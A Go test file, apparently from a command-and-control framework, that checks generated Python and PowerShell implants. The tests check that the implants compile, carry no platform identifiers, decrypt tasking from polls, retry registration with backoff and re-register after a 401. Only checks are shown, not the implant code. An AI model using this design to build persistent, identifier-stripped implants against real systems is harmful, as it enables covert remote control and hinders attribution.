package native

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func TestGeneratePythonPayloadCompiles(t *testing.T) {
	script, err := GeneratePayload("linux", "python", PayloadParams{
		BaseURL: "https://203.0.113.10:8443", PathToken: "pt", PayloadToken: "tok", Secret: "sec", PollSeconds: 5,
	})
	if err != nil {
		t.Fatal(err)
	}
	for _, banned := range []string{"pojun", "破军", "spa-api-recon"} {
		if strings.Contains(strings.ToLower(script), banned) {
			t.Fatalf("payload 不应包含平台标识 %q", banned)
		}
	}
	dir := t.TempDir()
	file := filepath.Join(dir, "implant.py")
	if err := os.WriteFile(file, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	py, err := exec.LookPath("python")
	if err != nil {
		py, err = exec.LookPath("python3")
	}
	if err != nil {
		t.Skip("python not available")
	}
	if out, err := exec.Command(py, "-m", "py_compile", file).CombinedOutput(); err != nil {
		t.Fatalf("python syntax: %v\n%s", err, out)
	}
}

func TestGeneratePowerShellPayloadParses(t *testing.T) {
	script, err := GeneratePayload("windows", "powershell", PayloadParams{
		BaseURL: "https://203.0.113.10:8443", PathToken: "pt", PayloadToken: "tok", Secret: "sec", PollSeconds: 5,
	})
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	file := filepath.Join(dir, "implant.ps1")
	if err := os.WriteFile(file, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	pwsh, err := exec.LookPath("pwsh")
	if err != nil {
		t.Skip("pwsh not available")
	}
	check := `$e=$null; [void][System.Management.Automation.Language.Parser]::ParseFile('` + strings.ReplaceAll(file, `'`, `''`) + `',[ref]$null,[ref]$e); if($e.Count){$e|%{$_.Message}; exit 1}`
	if out, err := exec.Command(pwsh, "-NoProfile", "-Command", check).CombinedOutput(); err != nil {
		t.Fatalf("powershell parse: %v\n%s", err, out)
	}
}

// 회귀: poll 응답은 {data: <sealed>}이며, 스크립트는 복호화한 뒤 tasks를 가져와야 한다; PowerShell
// 변수명은 대소문자를 구분하지 않으며, 응답 변수 이름을 $poll로 하면 안 됩니다($POLL 간격을 덮어씀).
func TestPayloadsDecryptPollResponse(t *testing.T) {
	py, _ := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if !strings.Contains(py, `open_env(resp["data"])`) {
		t.Fatal("python implant does not open the poll envelope")
	}
	ps, _ := GeneratePayload("windows", "powershell", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if !strings.Contains(ps, "OpenEnv $resp.data") || strings.Contains(ps, "$poll = Send") {
		t.Fatal("powershell implant must decrypt poll data without shadowing $POLL")
	}
}

// 회귀: 컨테이너/비대화형 shell에서는 USER/USERNAME이 종종 비어 있으므로 username은 getpass로 대체해야 합니다,
// 그렇지 않으면 세션 목록의 해당 열 전체가 빈 사용자 이름으로 표시됩니다(로컬 랩에서 실측).
func TestPythonPayloadUsernameFallsBackToGetpass(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "getpass.getuser") || !strings.Contains(py, `"username": whoami()`) {
		t.Fatal("python implant must fall back to getpass for username")
	}
}

// 회귀: 최초 등록 시 네트워크 지터/리스너 재시작 구간을 만나도 바로 종료하면 안 됨(로컬 컨테이너 실측:
// 서비스 재시작 후 host.docker.internal이 잠시 접근 불가하면 register 스크립트가 URLError를 던지며 바로 죽습니다).
// 두 템플릿 모두 지수 백오프 등록 재시도가 필수이며, 타임스탬프/서명은 매번 재계산.
func TestPayloadsRetryInitialRegister(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "def register_forever") || !strings.Contains(py, "SID = register_forever()") {
		t.Fatal("python implant must retry initial registration")
	}
	ps, err := GeneratePayload("windows", "powershell", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(ps, "function Register-Implant") || !strings.Contains(ps, "while (-not $script:SID)") {
		t.Fatal("powershell implant must retry initial registration")
	}
}

// 회귀: 서버 재시작 시 메모리 세션 키가 유실되며, 이전 SID는 이후 일괄 401입니다; 임플란트는 반드시 다시 등록해야 합니다,
// 그렇지 않으면 세션은 UI에서 끊기고 스크립트는 살아서 헛도는 상태가 되어, 작업이 영원히 전달되지 않습니다.
func TestPayloadsReRegisterAfterSessionLost(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "def establish") || !strings.Contains(py, `getattr(e, "code", None) == 401`) {
		t.Fatal("python implant must re-register on 401")
	}
	ps, err := GeneratePayload("windows", "powershell", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(ps, "function Establish") || !strings.Contains(ps, "$code -eq 401") {
		t.Fatal("powershell implant must re-register on 401")
	}
}
